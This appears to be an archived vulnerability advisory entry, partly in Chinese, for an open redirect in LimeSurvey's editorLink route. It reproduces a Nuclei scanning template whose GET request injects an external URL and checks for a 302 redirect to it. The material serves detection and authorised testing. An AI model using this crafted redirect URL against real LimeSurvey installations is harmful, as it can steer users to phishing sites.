---
title: 'limesurvey-open-redirect: LimeSurvey - Open Redirect via editorLink'
cve: ''
severity: 中危
type: ''
vendor: limesurvey
product: LimeSurvey
published: '2026-03-05'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/limesurvey/limesurvey-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/GvjHo7f1UiZYMuqo2hVJy75yEo4RnCv1Ud8MB6v_trq3_IxsZ8_XtKofpAJ8n19tF3OypevYmNWvTTgdhhPODlAgpItklAnVLRAMh1_h_Q
references:
- https://pentest-tools.com/vulnerabilities-exploits/limesurvey-open-redirect-via-editorlink_29003
- https://s4e.io/tools/limesurvey-open-redirect-via-editorlink-3935
- https://cve.imfht.com/poc_detail/002ecb11a269798a285c94e76c5feceeb142922a?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.0
---

# limesurvey-open-redirect: LimeSurvey - Open Redirect via editorLink

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GvjHo7f1UiZYMuqo2hVJy75yEo4RnCv1Ud8MB6v_trq3_IxsZ8_XtKofpAJ8n19tF3OypevYmNWvTTgdhhPODlAgpItklAnVLRAMh1_h_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：LimeSurvey
- **收录日期**：2026-03-05
- **PoC 状态**：Public

## 描述

LimeSurvey before 6.16.11 contains an open redirect vulnerability in the editorLink route. An attacker can craft a URL that redirects users to an arbitrary external site, potentially enabling phishing attacks.

## PoC

```yaml
id: limesurvey-open-redirect

info:
  name: LimeSurvey - Open Redirect via editorLink
  author: Melvin Lammerts
  severity: medium
  description: |
    LimeSurvey before 6.16.11 contains an open redirect vulnerability in the editorLink route. An attacker can craft a URL that redirects users to an arbitrary external site, potentially enabling phishing attacks.
  reference:
    - https://github.com/LimeSurvey/LimeSurvey/pull/4727
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    verified: true
    max-request: 1
    vendor: limesurvey
    product: limesurvey
  tags: limesurvey,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?r=editorLink&url=http://interact.sh/"

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'

      - type: word
        part: header
        words:
          - 'LS_AUTH_INIT'

      - type: status
        status:
          - 302
# digest: 4a0a00473045022062ce4e2af5af00981890b96c4f667c3ec0dbe2eb80da02b433458fa5033a6c63022100a81ebc68484357f8ef61a3a89d7c4383f4c3c94e4d81c222904864a97d495852:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_limesurvey-open-redirect-limesurvey-open-redirect-via-editorlink.yaml`](../../pocs/2026/2026_limesurvey-open-redirect-limesurvey-open-redirect-via-editorlink.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/limesurvey/limesurvey-open-redirect.yaml
- https://pentest-tools.com/vulnerabilities-exploits/limesurvey-open-redirect-via-editorlink_29003
- https://s4e.io/tools/limesurvey-open-redirect-via-editorlink-3935
- https://cve.imfht.com/poc_detail/002ecb11a269798a285c94e76c5feceeb142922a?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.0
